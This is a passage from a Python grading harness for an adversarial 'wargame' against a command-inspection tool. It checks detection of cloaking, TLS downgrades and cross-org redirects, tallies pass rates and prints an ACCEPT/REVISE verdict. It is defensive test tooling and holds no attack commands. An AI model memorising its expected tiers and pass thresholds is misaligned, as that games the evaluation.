                            failures.append(f"expected expanded_hops=2, got {rep.get('expanded_hops')}")
                    elif name == "ua_cloaking":
                        if not rep.get("cloaking_detected"):
                            failures.append("cloaking_detected was False")
                        if rep.get("tier") != "T4":
                            failures.append(f"expected T4, got {rep.get('tier')}")
                        if rep.get("pinned_commands"):
                            failures.append("must NOT pin cloaked payload")
                    elif name == "downgrade_redirect":
                        if not rep.get("downgrade_detected"):
                            failures.append("downgrade_detected was False")
                        if rep.get("tier") != "T4":
                            failures.append(f"expected T4, got {rep.get('tier')}")
                    elif name == "cross_org_redirect":
                        if not rep.get("cross_org_redirect"):
                            failures.append("cross_org_redirect was False")
                        if int(rep.get("tier_num", 0)) < 3:
                            failures.append(f"expected >= T3, got {rep.get('tier')}")
                    elif name == "valid_ca":
                        if int(rep.get("tier_num", 9)) > 2:
                            failures.append(f"expected <= T2, got {rep.get('tier')}")
                        if rep.get("expanded_hops") != 1:
                            failures.append(f"expected expanded_hops=1, got {rep.get('expanded_hops')}")
                        if not rep.get("pinned_commands"):
                            failures.append("expected pinned_commands for valid_ca")

                live_pki_results.append({
                    "scenario": name,
                    "tier": rep.get("tier"),
                    "expanded_hops": rep.get("expanded_hops"),
                    "cloaking_detected": rep.get("cloaking_detected"),
                    "downgrade_detected": rep.get("downgrade_detected"),
                    "cross_org_redirect": rep.get("cross_org_redirect"),
                    "used_sandbox_broker": True,
                    "failures": failures,
                    "passed": not failures,
                })

    return {
        "confinement_ok": confinement_ok,
        "attestation": attestation,
        "parity_results": parity_results,
        "live_pki_results": live_pki_results,
    }


def main() -> int:
    parser = argparse.ArgumentParser(description="Cycle 5 Multi-Vector Adversarial Wargame (H11)")
    parser.add_argument("--output", type=Path, default=None)
    args = parser.parse_args()

    all_functional = (
        SURFACE_A_PROBES
        + SURFACE_B_PROBES
        + SURFACE_C_TLS_OFFLINE_PROBES
        + SURFACE_D_PROBES
        + SURFACE_E_NON_CLI_PROBES
    )
    novelty = verify_novelty(all_functional)

    func_results = [evaluate_functional_probe(p) for p in all_functional]
    ssrf_results = run_ssrf_audit()
    stress_results = run_dos_and_redos_stress()
    sandbox_bundle = run_surface_f_sandbox_and_live_pki()

    # Aggregate surface-by-surface counts
    surfaces = ("A_powershell", "B_python_ast", "C_tls_offline", "D_bash_system", "E_non_cli")
    surface_summary: dict[str, dict[str, Any]] = {}
    for s in surfaces:
        items = [r for r in func_results if r["surface"] == s]
        passed = sum(1 for r in items if r["passed"])
        surface_summary[s] = {
            "passed": passed,
            "total": len(items),
            "failed": len(items) - passed,
            "pass_rate_pct": round(100.0 * passed / max(1, len(items)), 2),
        }

    ssrf_passed = sum(1 for r in ssrf_results if r["passed"])
    live_pki_passed = sum(1 for r in sandbox_bundle["live_pki_results"] if r["passed"])
    stress_passed = sum(1 for r in stress_results if r["passed"])
    parity_passed = sum(1 for r in sandbox_bundle["parity_results"] if r["passed"])

    surface_summary["C_ssrf_firewall"] = {
        "passed": ssrf_passed,
        "total": len(ssrf_results),
        "failed": len(ssrf_results) - ssrf_passed,
    }
    surface_summary["C_live_vm_pki"] = {
        "passed": live_pki_passed,
        "total": len(sandbox_bundle["live_pki_results"]),
        "failed": len(sandbox_bundle["live_pki_results"]) - live_pki_passed,
    }
    surface_summary["F_sandbox_parity"] = {
        "passed": parity_passed,
        "total": len(sandbox_bundle["parity_results"]),
        "failed": len(sandbox_bundle["parity_results"]) - parity_passed,
        "confinement_ok": sandbox_bundle["confinement_ok"],
    }
    surface_summary["stress_redos_dos"] = {
        "passed": stress_passed,
        "total": len(stress_results),
        "failed": len(stress_results) - stress_passed,
    }

    total_checks = (
        len(func_results)
        + len(ssrf_results)
        + len(sandbox_bundle["live_pki_results"])
        + len(sandbox_bundle["parity_results"])
        + len(stress_results)
    )
    total_passed = (
        sum(1 for r in func_results if r["passed"])
        + ssrf_passed
        + live_pki_passed
        + parity_passed
        + stress_passed
    )
    overall_pass_pct = round(100.0 * total_passed / max(1, total_checks), 2)

    func_failures = [r for r in func_results if not r["passed"]]
    critical_evasions = [r for r in func_failures if r["critical"]]
    ssrf_failures = [r for r in ssrf_results if not r["passed"]]
    stress_failures = [r for r in stress_results if not r["passed"]]
    parity_failures = [r for r in sandbox_bundle["parity_results"] if not r["passed"]]
    live_pki_failures = [r for r in sandbox_bundle["live_pki_results"] if not r["passed"]]

    verdict = (
        "ACCEPT"
        if (
            not ssrf_failures
            and not stress_failures
            and not parity_failures
            and not live_pki_failures
            and sandbox_bundle["confinement_ok"]
            and not critical_evasions
            and overall_pass_pct >= 95.0
        )
        else "REVISE"
    )

    report = {
        "audit_target": "Cycle 5 Multi-Vector Wargame (H11) — Unified research/bash-inspector-v3 (1827792)",
        "vm_kernel": f"{platform.system()} {platform.release()} ({platform.machine()})",
        "python_version": platform.python_version(),
        "out_of_corpus_verification": novelty,
        "summary": {
            "total_checks": total_checks,
            "total_passed": total_passed,
            "total_failed": total_checks - total_passed,
            "overall_pass_pct": overall_pass_pct,
            "critical_evasion_count": len(critical_evasions),
            "ssrf_bypass_count": len(ssrf_failures),
            "stress_redos_dos_failures": len(stress_failures),
            "sandbox_confinement_ok": sandbox_bundle["confinement_ok"],
            "sandbox_parity_failures": len(parity_failures),
            "live_pki_failures": len(live_pki_failures),
            "verdict": verdict,
        },
        "surfaces": surface_summary,
        "sandbox_attestation": sandbox_bundle["attestation"],
        "functional_failures": func_failures,
        "ssrf_failures": ssrf_failures,
        "stress_failures": stress_failures,
        "parity_failures": parity_failures,
        "live_pki_failures": live_pki_failures,
        "all_functional_results": func_results,
        "all_ssrf_results": ssrf_results,
        "all_stress_results": stress_results,
        "all_parity_results": sandbox_bundle["parity_results"],
        "all_live_pki_results": sandbox_bundle["live_pki_results"],
    }

    if args.output:
        args.output.parent.mkdir(parents=True, exist_ok=True)
        args.output.write_text(json.dumps(report, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")

    print("=" * 76)
    print(f"CYCLE 5 MULTI-VECTOR ADVERSARIAL WARGAME (H11) — VM: {report['vm_kernel']}")
    print("=" * 76)
    print(f"Out-of-corpus unseen : {novelty['verified_100pct_unseen']}")
    print(f"Overall pass rate    : {total_passed}/{total_checks} ({overall_pass_pct}%)")
    for k, v in surface_summary.items():
        print(f"  - {k:20s}: {v['passed']}/{v['total']} passed (failed={v['failed']})")
    print(f"Phase-2 confinement  : {'PASS' if sandbox_bundle['confinement_ok'] else 'FAIL'} {sandbox_bundle['attestation']}")
    print(f"Critical evasions    : {len(critical_evasions)}")
    print(f"SSRF bypasses        : {len(ssrf_failures)}")
    print(f"ReDoS / AST DoS fail : {len(stress_failures)}")
    print(f"FORMAL VERDICT       : {verdict}")
    print("=" * 76)
    if func_failures:
        print("\n[FAIL] FUNCTIONAL PROBE FAILURES:")
        for r in func_failures:
            print(f"  - {r['probe_id']} ({r['surface']}): tier={r.get('tier')} exp={r.get('expected_tier_range')} fails={r['failures']} :: {r['title']}")
    if ssrf_failures:
        print("\n[CRITICAL] SSRF FIREWALL BYPASSES:")
        for r in ssrf_failures:
            print(f"  - {r['probe_id']} ({r['url']}): {r['failures']}")
    if stress_failures:
        print("\n[HIGH] ReDoS / AST DoS STRESS FAILURES:")
        for r in stress_failures:
            print(f"  - {r['probe_id']}: {r['elapsed_ms']} ms crash={r['crash']!r} timeout={r['timed_out']}")
    if live_pki_failures:
        print("\n[CRITICAL] LIVE KVM VM PKI FAILURES:")
        for r in live_pki_failures:
            print(f"  - {r['scenario']}: {r['failures']}")
    if parity_failures:
        print("\n[CRITICAL] SANDBOX PARITY FAILURES:")
        for r in parity_failures:
            print(f"  - {r['probe_id']}: direct={r['direct_tier']} sandbox={r['sandbox_tier']} crash={r['crash']!r}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
